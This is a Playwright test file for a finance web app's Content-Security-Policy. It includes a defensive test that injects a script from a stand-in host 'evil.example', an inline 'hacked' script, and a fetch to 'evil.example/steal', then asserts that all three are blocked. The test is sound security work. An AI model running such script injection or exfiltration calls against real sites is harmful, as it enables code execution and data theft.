import { expect, type Page, test } from "@playwright/test";
import { startSession } from "./support/session";

/** Anota en la consola todo lo que la política bloquee. */
async function watchPolicy(page: Page): Promise<string[]> {
	const blocked: string[] = [];
	page.on("console", (message) => {
		if (message.text().startsWith("CSP ")) {
			blocked.push(message.text());
		}
	});
	await page.addInitScript(() => {
		document.addEventListener("securitypolicyviolation", (event) => {
			console.log(`CSP ${event.effectiveDirective} ${event.blockedURI}`);
		});
	});
	return blocked;
}

test.beforeEach(({ page }) => startSession(page));

test("RNF-5: the whole app works with the security policy of vercel.json", async ({
	page,
}) => {
	const blocked = await watchPolicy(page);
	const response = await page.goto("/");
	expect(response?.headers()["content-security-policy"]).toContain(
		"script-src 'self'; connect-src 'self'",
	);
	await page.evaluate(() => navigator.serviceWorker.ready);

	for (const [path, title] of [
		["/", "Inicio"],
		["/movimientos", "Movimientos"],
		["/cuentas", "Cuentas"],
		["/mas/categorias", "Categorías"],
		["/mas", "Más"],
	]) {
		await page.goto(path);
		await expect(
			page.getByRole("heading", { level: 1, name: title }),
		).toBeVisible();
	}
	// Los diálogos agregan estilos propios.
	await page.getByRole("button", { name: "Cerrar todas las sesiones" }).tap();
	await expect(page.getByRole("dialog")).toBeVisible();
	await page.getByRole("button", { name: "Cancelar" }).tap();
	await page.getByRole("button", { name: "Registrar movimiento" }).tap();
	await expect(page.getByRole("textbox", { name: "Monto" })).toBeVisible();

	expect(blocked).toEqual([]);
});

test("RNF-5: foreign code does not run and nothing leaves to other servers", async ({
	page,
}) => {
	const blocked = await watchPolicy(page);
	let isReached = false;
	await page.route("https://evil.example/**", (route) => {
		isReached = true;
		return route.fulfill({ contentType: "text/javascript", body: "" });
	});
	await page.goto("/");
	await page.evaluate(async () => {
		for (const source of ["https://evil.example/x.js", null]) {
			const script = document.createElement("script");
			if (source) {
				script.src = source;
			} else {
				script.textContent = "window.name = 'hacked'";
			}
			document.head.append(script);
		}
		await fetch("https://evil.example/steal").catch(() => {});
	});

	await expect.poll(() => blocked.length).toBe(3);
	expect(blocked.filter((text) => text.includes("script-src"))).toHaveLength(2);
	expect(blocked.filter((text) => text.includes("connect-src"))).toHaveLength(
		1,
	);
	expect(await page.evaluate(() => window.name)).toBe("");
	expect(isReached).toBe(false);
});
